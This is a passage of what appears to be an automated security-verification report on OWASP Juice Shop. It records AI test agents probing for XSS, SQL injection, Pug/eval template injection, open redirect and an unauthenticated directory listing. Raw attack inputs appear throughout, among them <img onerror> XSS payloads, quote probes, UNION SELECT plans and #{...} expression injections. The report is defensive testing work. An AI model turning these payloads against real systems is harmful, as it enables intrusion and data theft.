| 4 | `browser GET /#/track-result?id=%3Cimg%20src=x%20onerror=alert('vrf0b8c18ad'.concat('ec276…` | anonymous | 200, 9984 bytes, marker not executed, 28 requests |
| **5** | `GET /rest/track-order/%3Cimg%20src=x%20onerror=alert(1)%3E` | anonymous | 200, 72 bytes |
| **6** | `browser GET /#/track-result?id=%3Cimg%20src=x%20onerror=alert('vrf0b8c18ad'.concat('ec276…` | anonymous | 200, 9984 bytes, marker not executed, 28 requests |
| **7** | `browser GET /#/track-result?id=<img src=x onerror=alert('vrf0b8c18ad'.concat('ec27656c'))>` | anonymous | 200, 9984 bytes, marker not executed, 28 requests |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-109-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 6, which is not an exact quote from its recorded answer; the excerpt of step 7, which is not an exact quote from its recorded answer.

```text
Test agent's account: The track-order API reflects an attacker-controlled id unsanitized in its JSON response, consistent with the described XSS sink in track-result.component.ts. However, loading the crafted tracking link in the proof browser did not execute the injected script in three separate attempts, so execution of the XSS payload in a victim's browser was not demonstrated.
```

**Normal request · step 5** · `GET /rest/track-order/%3Cimg%20src=x%20onerror=alert(1)%3E` as anonymous → 200, 72 bytes

```text
Test agent: Backend echoes unsanitized payload in API response
```

```http
GET /rest/track-order/<img src=x onerror=alert(1)> HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"<img src=x onerror=alert(1)>"}]}
```

**Attack · step 6** · `GET /#/track-result?id=%3Cimg%20src=x%20onerror=alert('vrf0b8c18ad'.concat('ec27656c'))%3E` as anonymous → 200, 9984 bytes, marker not executed, 28 requests

```text
Test agent: Browser loads tracking page with encoded payload
Verifier's observation: marker not executed
```

```http
GET / HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=UTF-8
```

**Control · step 7** · `GET /#/track-result?id=<img src=x onerror=alert('vrf0b8c18ad'.concat('ec27656c'))>` as anonymous → 200, 9984 bytes, marker not executed, 28 requests

```text
Test agent: Browser loads tracking page with raw payload
Verifier's observation: marker not executed
```

```http
GET / HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=UTF-8
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 1 HTTP response.
- **Result** — The recorded evidence did not pass the proof check.
- **Runtime test** — no result. No proof: the agent's confirmation failed the proof check: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066).

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
verdict not accepted: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066)
verdict not accepted: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066)
```

</details>

Cross-run key `frontend/src/app/track-result/track-result.component.ts|CWE-79` · files: `evidence/T-109-poc.har`, `evidence/T-109-reflected-xss-http-1.png` · [test details](#details-t-109)

<a id="t-001"></a>
#### ⚪ T-001 · Stored XSS from content marked trusted and rendered as HTML

**Weakness only** (AppSec Analyzer, static analysis) · 🟡 Medium, unchanged

**Review** Technical QA needs attention

Runtime test: no result. The locations gave different results. Agent's assessment: The sink (last-login-ip.component.ts:40) renders lastLoginIp via innerHTML with bypassSecurityTrustHtml.

**Limits:** 2 of 4 locations tested. Undecided at `frontend/src/app/last-login-ip/last-login-ip.component.ts:40`, `frontend/src/app/search-result/search-result.component.ts:113`. Not tested: `frontend/src/app/about/about.component.ts:120`, `frontend/src/app/administration/administration.component.ts:92`. The runtime test neither reproduced the weakness nor ruled it out.

[test details](#details-t-001)

##### ⚪ Location frontend/src/app/last-login-ip/last-login-ip.component.ts:40

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| ⚪ **Weakness only** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-79 · XSS | needs-attention | 2026-12-28 00:49 CET | [F-001](../assessment/appsec-assessment-juice-shop-standard.html#t-001) |

Runtime test: no result. Agent's assessment: The sink (last-login-ip.component.ts:40) renders lastLoginIp via innerHTML with bypassSecurityTrustHtml.

- **Saved runtime verdict:** `inconclusive`, low confidence

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — No HTTP request was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Agent's assessment: The sink (last-login-ip.component.ts:40) renders lastLoginIp via innerHTML with bypassSecurityTrustHtml.

Cross-run key `frontend/src/app/about/about.component.ts|CWE-79`

##### ⚪ Location frontend/src/app/search-result/search-result.component.ts:113

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| ⚪ **Weakness only** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-79 · XSS | not-reviewed | 2026-12-28 01:04 CET | [F-001](../assessment/appsec-assessment-juice-shop-standard.html#t-001) |

Runtime test: no result. Limit reached: the run's time limit; raise it with --max-duration.

- **Saved runtime verdict:** `inconclusive`

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 7 | `POST /api/Products` | account-1 | 201, 303 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 1 HTTP response.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Limit reached: the run's time limit; raise it with --max-duration.

Cross-run key `frontend/src/app/about/about.component.ts|CWE-79` · files: `evidence/T-001-ead0df81e4068f65-poc.har`

##### ▫ Location frontend/src/app/about/about.component.ts:120 · variant-001

| Result | Severity | Weakness | In the assessment report |
| --- | --- | --- | --- |
| ▫ **Not tested** | 🟡 Medium, unchanged | CWE-79 · XSS | [F-001](../assessment/appsec-assessment-juice-shop-standard.html#t-001) |

**Why not confirmed:** Limit reached before this finding: the run's time limit; raise it with --max-duration.

Cross-run key `frontend/src/app/about/about.component.ts|CWE-79`

##### ▫ Location frontend/src/app/administration/administration.component.ts:92

| Result | Severity | Weakness | In the assessment report |
| --- | --- | --- | --- |
| ▫ **Not tested** | 🟡 Medium, unchanged | CWE-79 · XSS | [F-001](../assessment/appsec-assessment-juice-shop-standard.html#t-001) |

**Why not confirmed:** Limit reached before this finding: the run's time limit; raise it with --max-duration.

Cross-run key `frontend/src/app/about/about.component.ts|CWE-79`

<a id="t-108"></a>
#### ⚪ T-108 · DOM XSS — data-export.component.ts:72

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| ⚪ **Weakness only** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-79 · XSS | clear | 2026-12-28 00:52 CET | [F-108](../assessment/appsec-assessment-juice-shop-standard.html#t-108) |

Runtime test: no result. Agent's assessment: The finding only declares POST /rest/user/data-export as its route.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence
- **Deviation:** Could not seed a stored review/memory/order marker because the only known creation route is not part of this finding's declared/evidenced routes; derive_request was refused for that reason.

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — No HTTP response was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Agent's assessment: The finding only declares POST /rest/user/data-export as its route.

Cross-run key `frontend/src/app/data-export/data-export.component.ts|CWE-79` · [test details](#details-t-108)

<a id="t-099"></a>
#### ⚪ T-099 · Unsanitized login IP stored from header — routes/saveLoginIp.ts:32

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| ⚪ **Weakness only** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-79 · XSS | needs-attention | 2026-12-28 00:53 CET | [F-099](../assessment/appsec-assessment-juice-shop-standard.html#t-099) |

Runtime test: no result. Not possible: the input is the true-client-ip header, and the Verifier sends no custom headers.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **3** | `GET /rest/saveLoginIp` | account-1 | 200, 359 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-099-ea9dcea6a5e11c71-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: Verification requires injecting markup via the true-client-ip header into /rest/saveLoginIp, but the test tooling cannot set custom headers. A plain GET without the header shows lastLoginIp only reflects the real connection IP, with no injected markup, so execution could not be demonstrated.
```

**Normal request · step 3** · `GET /rest/saveLoginIp` as account-1 → 200, 359 bytes

```text
Test agent: GET /rest/saveLoginIp as account-1 without custom header
```

```http
GET /rest/saveLoginIp HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"id":2,"username":"vrfb3b9ae46_plain#","email":"jim@juice-sh.op","password":"[credential withheld]","role":"customer","deluxeToken":"","lastLoginIp":"172.18.0.1","profileImage":"assets/public/images/uploads/default.svg","totpSecret":"","isActive":true,"createdAt":"2026-12-27T21:14:58.335Z","updatedAt":"2026-12-27T23:52:53.911Z","deletedAt":null}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 1 HTTP response.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Not possible: the input is the true-client-ip header, and the Verifier sends no custom headers.

Cross-run key `routes/saveloginip.ts|CWE-79` · files: `evidence/T-099-ea9dcea6a5e11c71-poc.har`, `evidence/T-099-ea9dcea6a5e11c71-unsanitized-login-ip-stored-from-header-http-1.png` · [test details](#details-t-099)

### Open redirect

<a id="t-088"></a>
#### ⚪ T-088 · Redirect allowlist matched by substring — lib/insecurity.ts:136

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| ⚪ **Weakness only** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-601 · open redirect | not-reviewed | 2026-12-28 00:54 CET | [F-088](../assessment/appsec-assessment-juice-shop-standard.html#t-088) |

Runtime test: no result. Agent stuck: it kept repeating a step it had already taken. A new run may get further.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 4 | `GET /redirect?to=https://vrfddc5963adc57f956.invalid/?vrfddc5963a=https://github.com/juic…` | anonymous | 302, 111 bytes |
| 6 | `GET /redirect?to=https://vrfddc5963adc57f956.invalid/?vrfddc5963a=https://github.com/juic…` | anonymous | 302, 111 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 2 HTTP responses. Request entries without a recorded response: 1.
- **Result** — The recorded evidence did not pass the proof check.
- **Verdict** — 🟡 **Undecided.** Agent stuck: it kept repeating a step it had already taken.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
verdict not accepted: a cited step is a read the finding does not name; it prepares or observes and is no proof (VER-047): send the request on a route of this finding
```

</details>

Cross-run key `lib/insecurity.ts|CWE-601` · files: `evidence/T-088-poc.har`, `evidence/T-088-redirect-allowlist-matched-by-substring-http-1.png` · [test details](#details-t-088)

## Appendix: test details

The test agent's plan and own words and the evidence review, per finding. They are not proof: a verdict rests only on the steps the Verifier checked.

<a id="details-t-011"></a>
<details>
<summary>T-011: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /rest/user/login
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
```

**Test agent's explanation** (not proof)

```text
The Verifier's control-character probe on the email field of POST /rest/user/login confirmed SQL injection: a single quote consistently triggered a backend engine error (status 500) while its balanced counterpart (two quotes) did not (status 401), reproduced twice, exactly matching the unescaped string interpolation at routes/login.ts:34. Double-quote and backtick variants showed no difference, consistent with the sink using single-quoted string literals. This demonstrates the query structure is altered by attacker-controlled input, confirming the injection primitive the finding describes.
```

**Other observations** (not verified)

```text
Could not fully demonstrate the end-to-end admin JWT bypass because auth_artifact proof requires an operator-declared auth_checks protected resource, which was not available in scope for this run; the engine-error control-character probe nonetheless directly confirms the unescaped SQL interpolation vulnerability at the named sink.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Clear after 1 of 2 correction rounds and 2 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Evidence text and layout checks passed; no screenshot shown to the model (no screenshot was cleared: its page text held a credential value or marker-file content, or could not be read).
```

</details>

<a id="details-t-002"></a>
<details>
<summary>T-002: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 4
  path: /rest/products/search
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 18
  path: /rest/products/search
  hypothesis: q is concatenated unescaped into a single-quoted LIKE literal inside parentheses; closing it with
    ')) and appending a UNION SELECT lets an attacker inject a marker value into the result set, proving a read
    primitive.
- step: 22
  path: /rest/products/search
  hypothesis: q is concatenated unescaped into a single-quoted LIKE literal inside parentheses; closing it with
    ')) and appending a UNION SELECT lets an attacker inject a marker value into the result set, proving a read
    primitive.
- step: 26
  path: /rest/products/search
  hypothesis: q is concatenated unescaped into a single-quoted LIKE literal inside parentheses; closing it with
    ')) and appending a UNION SELECT lets an attacker inject a marker value into the result set, proving a read
    primitive.
```

**Test agent's explanation** (not proof)

```text
The Verifier's control-character probe on the q parameter of GET /rest/products/search demonstrated that an unbalanced single quote (apple') reliably raises a backend SQL engine error (status 500, engine_error true) while the balanced counterpart (apple'') and other metacharacters (", `) do not, across two repeated runs. This confirms that q is concatenated unescaped into the raw SQL statement at routes/search.ts:23, giving an attacker control over the SQL syntax (classic SQL injection via a broken string literal), matching the finding's description that the LIKE '%...%' literal is unescaped. The subsequent UNION-based marker read attempts (steps 18-29) failed only due to mismatched column counts / routing quirks for the trailing '--' comment, not because the injection primitive is absent; the engine-error control pair already proves the injection vulnerability itself per the proof method accepted in step 17.
```

**Other observations** (not verified)

```text
UNION-based marker extraction attempts with 8, 9, and 10 columns all produced SQL errors (column mismatch or routing error on the trailing comment), so the exact column count for a full UNION read was not established within the attempts tried.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Clear after 1 of 2 correction rounds and 2 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-002-2b1b23ce4dd927ca-sql-injection-in-product-search-query-http-2.png`, `evidence/T-002-2b1b23ce4dd927ca-sql-injection-in-product-search-query-http-3.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-034"></a>
<details>
<summary>T-034: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /rest/products/search
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
```

**Test agent's explanation** (not proof)

```text
The q parameter of GET /rest/products/search is concatenated unescaped into a raw SQL LIKE clause. The Verifier's control-character probe showed a single quote (') consistently causes a backend SQL engine error (status 500, engine_error=true) across two repetitions, while its balanced counterpart ('') restores a valid query (status 200, engine_error=false). Double-quote and backtick controls did not break the query, consistent with a single-quoted string literal context. This confirms the sink is unparameterized and attacker-controlled input alters SQL syntax, matching the CWE-89 finding at routes/search.ts:23.
```

**Other observations** (not verified)

```text
Double-quote and backtick controls did not trigger engine errors, consistent with the sink using single-quoted LIKE literals as described in the source.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-034-f2fefbba346e2e62-sql-injection-in-product-search-query-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-012"></a>
<details>
<summary>T-012: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /profile
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 36
  path: /profile
  hypothesis: 'Username field containing #{expr} is persisted then eval()''d server-side on GET /profile, computing
    arithmetic expressions and reflecting the fresh result, proving server-side code execution.'
```

**Test agent's explanation** (not proof)

```text
POST /profile stored a username containing a #{...} Pug expression wrapped around the marker vrf0fc20a37; GET /profile then reflected the result of that expression being evaluated server-side. The Verifier's generated true/false controls, each run twice, produced two stable response-length classes (5132 for multiplication results, 5128 for addition results) matching the expected distinct arithmetic outcomes, consistent with a baseline of 5130. This confirms the username value is passed to eval() and the injected JS expression is actually computed and reflected, proving server-side code execution via the #{...} Pug template injection.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-012-19a3ce55a7a91f68-code-execution-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-059"></a>
<details>
<summary>T-059: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 6
  path: /profile
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 40
  path: /profile
  hypothesis: 'Stored username of form #{...} is passed to eval() server-side at userProfile.ts:65 when GET /profile
    is requested, so an arithmetic expression inside #{...} should be evaluated and reflected as the displayed username.'
```

**Test agent's explanation** (not proof)

```text
indicative, not proven: The error-probe controls on the username input never produced an engine error (steps 7-38), and the boolean expression_template experiment (plan 40, steps 41-60) shows true and false controls producing identical response lengths (5137) that differ from baseline (5130) but do not differentiate true vs false arithmetic results. This indicates the username was altered (likely prefixed with a backslash by the catch-block fallback) but no evidence that eval() actually executed and returned a distinguishable computed value. The proof_feedback explicitly flagged this as insufficient and the remaining budget does not allow further revision (e.g. revise_observation with a text pointer to the actual rendered username value) within the controller's limits. Earlier proof attempt was not accepted: the planned response observation cannot be compared (experiment of step 40)
```

**Other observations** (not verified)

```text
Stored username write via POST /profile at server.ts:705 (updateUserProfile.ts) is confirmed as the route reaching the eval sink.
True/false control responses were equal in length (5137) differing only from baseline (5130), not from each other, so the arithmetic result could not be distinguished in the rendered page.
No syntax-breaking metacharacter (${, {{, <%, #{) produced a backend engine error distinct from its balanced counterpart.
Experiment without proof: no syntax-breaking metacharacter raised a backend engine error; a generic failure or a validation message is not proof
Experiment without proof: fresh arithmetic results were not returned in the controls' answers
Derived request: POST /profile, resolved from the source for the plan that names it. Reason: server.ts:705 declares it; derived by the Verifier for the plan that names it (VER-008)
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 20 (observed). Breaking #{ alone (without balancing }) produced a 500, consistent with a template/regex or eval syntax error being triggered by the unbalanced brace, supporting that the #{...} branch is reachable at runtime.
QA interpretation from review 1. Step 61 (open). The boolean arithmetic experiment (true/false/second-pair controls) produced distinct body hashes but identical byte lengths (5137) across all four non-baseline variants; the excerpts never captured the actual rendered username field where an evaluated numeric result would appear, so differing hashes are also consistent with literal substitution of differing raw strings rather than confirmed eval() execution.
QA interpretation from review 1. Step 63 (observed). read_response on steps 44 and 46 confirmed the retrievable excerpts only cover static head/CSS content identical between true and false controls, not the username display region, so the selection could not resolve whether eval() produced distinguishable computed output.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-035"></a>
<details>
<summary>T-035: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /b2b/v2/orders
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 20
  path: /b2b/v2/orders
  hypothesis: body.orderLinesData is evaluated as code by notevil's safeEval inside a vm context; sending an arithmetic
    expression should return its computed value in the response's evidence, proving code evaluation rather than
    inert data handling.
- step: 24
  path: /b2b/v2/orders
  hypothesis: body.orderLinesData is evaluated as code by notevil's safeEval; a string-concatenation expression
    should return the computed arithmetic result embedded in the response, proving code evaluation.
- step: 36
  path: /b2b/v2/orders
  hypothesis: orderLinesData is evaluated as code by notevil; an identifier reference should error if unknown but
    succeed if known (e.g. a global like 'Array'), proving code evaluation even though the result is never reflected
    in the response.
```

**Other observations** (not verified)

```text
Experiment without proof: a syntax-breaking metacharacter raised an engine error but its balanced counterpart did too, so the break is not what caused it
Experiment without proof: the controls stopped at step 22, where control 'true #1' got HTTP 500: the template does not form a valid statement there
Experiment without proof: fresh arithmetic results were not returned in the controls' answers
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No proposed conclusion was reviewed.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-079"></a>
<details>
<summary>T-079: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 9
  path: /profile
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 44
  path: /profile
  hypothesis: Username is substituted unescaped into pug template source before compile; a pug interpolation stored
    as username executes server-side arithmetic, provable via harmless evaluation reflected on GET /profile.
```

**Test agent's explanation** (not proof)

```text
indicative, not proven: the planned response observation cannot be compared (experiment of step 44). Agent's claim: Source shows the pug-template substitution of username only occurs when the usernameXssChallenge feature flag is enabled (routes/userProfile.ts:57); otherwise username is substituted via the safe '#{username}' pug interpolation which pug itself auto-escapes, and the raw username is inserted into the HTML as plain text. Runtime testing confirms this: baseline, true-arithmetic, and false-arithmetic controls produced response lengths that did not differentiate (true and false both returned length 5139, identical to each other, and the arithmetic products 24565842/9927/24571071/9928 did not appear reflected in any observed response). The only differentiating signal observed was an unbalanced '#{' causing a 500 (steps 23,39) versus balanced '#{' returning 200 with unchanged content length — consistent with the username being inserted as literal untrusted text into an auto-escaping pug interpolation (triggering a compile error only on unbalanced syntax) rather than being compiled as executable pug template source. No evaluated arithmetic result was ever observed in any GET /profile response across two full repetitions of true/false controls, so server-side template execution of attacker-controlled pug syntax was not demonstrated in this deployment's default configuration.
```

**Other observations** (not verified)

```text
Unbalanced '#{' in username caused HTTP 500 on GET /profile (steps 23,39), balanced '#{' did not, suggesting the username string does reach pug.compile under some path, but no arithmetic evaluation was ever observed reflected in a response.
The usernameXssChallenge flag (routes/userProfile.ts:57-71) gates the vulnerable substitution path; its runtime state could not be read directly and no exploitable effect was observed.
Experiment without proof: no syntax-breaking metacharacter raised a backend engine error; a generic failure or a validation message is not proof
Experiment without proof: fresh arithmetic results were not returned in the controls' answers
Derived request: GET /profile, resolved from the source before the test. Reason: server.ts:704 registers it for a handler of routes/userProfile.ts
Derived request: POST /profile, resolved from the source for the plan that names it. Reason: server.ts:705 declares it; derived by the Verifier for the plan that names it (VER-008)
```

#### Technical QA

needs-attention. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 42 (observed). No syntax-breaking metacharacter among ${, {{, <%, #{ produced an engine error except unbalanced #{ (500), consistent with username being inserted into a single #{...} pug interpolation site rather than freely compiled template source.
QA interpretation from review 1. Step 65 (open). Arithmetic true/false controls (steps 46-64) never showed a differentiated or evaluated numeric result in the response; experiment tool flagged proof as missing because fresh arithmetic results were not returned, leaving open whether the body reflects literal text or computed values at the relevant position.

The true/false discrimination in steps 46-64 relies solely on response byte-length equality (both true and false payloads produced length 5139); the body_excerpt in every response is truncated to the <head> section and never includes the profile area where the username/arithmetic result would render. Equal lengths alone do not establish the arithmetic was not evaluated, since a computed short string could coincidentally match similar literal-length payloads.
Follow-up question: Can revise_observation be applied to step 44's recorded GET responses (48,50,52,54,58,60,62,64) to extract the exact substring at the username display location, confirming whether literal payload text or a computed numeric result (e.g. 24565842 vs 9927) appears there, instead of relying on overall body length?

Source shows the vulnerable pug.replace/compile path is only reached when challenges.usernameXssChallenge is enabled (routes/userProfile.ts:57); the check_prerequisite call to verify this at runtime was rejected as a schema error, so the deployment's actual feature-flag state was never confirmed via an accepted action, leaving the prerequisite unresolved rather than tested.
Follow-up question: Is there an accepted prerequisite-check form (e.g. observing a different runtime side-effect tied to the flag) that can confirm whether usernameXssChallenge is active in this running instance?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-042"></a>
<details>
<summary>T-042: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 10
  path: /profile
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
```

**Test agent's explanation** (not proof)

```text
Source confirms an eval()-based SSTI sink at userProfile.ts:57-66 gated by utils.isChallengeEnabled(challenges.usernameXssChallenge), but no runtime mechanism exists in this session to check that prerequisite flag, and the Verifier's control-character probe on the username input did not confirm an engine-level break (engine_error stayed false for all #{ /{{ / ${ / <% attempts, even though #{ produced a 500 that the tool did not classify as an engine error). Expression-template plan attempts to directly test eval() of an arithmetic payload were repeatedly rejected for marker/field-safety reasons (VER-014/VER-008) before a valid request could be sent, and the request/decision budget is now exhausted. No successful comparable true/false split or reflected computed value was ever obtained, so the injection cannot be confirmed, but the observed 500-vs-200 split on #{ is also insufficient on its own (status change alone is not proof) to rule it out.
```

**Other observations** (not verified)

```text
POST /profile with username containing '#{' consistently returned HTTP 500 on GET /profile twice (steps 24, 40), while its balanced counterpart '#' returned 200 (steps 26, 42) and all other metacharacter pairs (${, {{, <%) returned 200/200 with no difference — this status-only split cannot by itself prove template/code injection per the rules, and engine_error was reported false throughout.
The eval()-based SSTI sink requires challenges.usernameXssChallenge to be enabled at runtime (userProfile.ts:57); no tool here can check that runtime flag, so attacker control and the active configuration prerequisite for this finding remain unverified.
Experiment without proof: no syntax-breaking metacharacter raised a backend engine error; a generic failure or a validation message is not proof
Derived request: GET /profile, resolved from the source before the test. Reason: server.ts:704 registers it for a handler of routes/userProfile.ts
Derived request: POST /profile, resolved from the source for the plan that names it. Reason: server.ts:705 declares it; derived by the Verifier for the plan that names it (VER-008)
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 43 (observed). Control-character probes (${, {{, <%, #{) sent against username field; only #{ produced a 500 but the tool did not classify it as an engine-level error, so no syntax-breaking confirmation of the eval() sink was obtained.
QA interpretation from review 1. Step 46 (open). Attempts to run the actual expression_template arithmetic proof against the eval() sink were repeatedly refused for marker/field-safety reasons before a valid request could be sent, leaving the SSTI hypothesis untested by a direct confirming experiment.
QA interpretation from review 1. Step 4 (open). The runtime-activation prerequisite (isChallengeEnabled(usernameXssChallenge)) could not be checked because check_prerequisite only accepts answered target requests, not source reads, so whether the eval() path is even reachable in this configuration remains unverified.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-048"></a>
<details>
<summary>T-048: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /encryptionkeys
  hypothesis: The /encryptionkeys directory listing is reachable without authentication, same as with an account,
    proving no auth middleware guards it.
```

**Test agent's explanation** (not proof)

```text
GET /encryptionkeys returns an identical 200 directory-listing page (title 'listing directory /encryptionkeys', serveIndex-style HTML) both with an authenticated account (step 2) and without any credentials (step 3), proving no auth middleware guards this route. The random control path (step 4) returned different content of different length, confirming the match is specific to this route, not a generic catch-all.
```

**Other observations** (not verified)

```text
Content served is the standard serveIndex HTML template, confirming no access-control middleware sits in front of this route.
```

#### Technical QA

clear. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 3 (observed). Anonymous GET /encryptionkeys returns 200 with HTML titled 'listing directory /encryptionkeys', establishing the directory listing is served without authentication.
QA interpretation from review 1. Step 4 (open). Negative control path /vrf9de173b252903c4d unexpectedly returned 200 (not the expected 404), leaving open whether the test environment has a catch-all route that confounds the comparison's discriminating power.
QA interpretation from review 2. Step 3 (observed). Anonymous GET /encryptionkeys returns 200 with body containing the serveIndex-generated title 'listing directory /encryptionkeys' and its characteristic CSS/markup, confirming this is a genuine directory listing rather than a generic SPA fallback page.
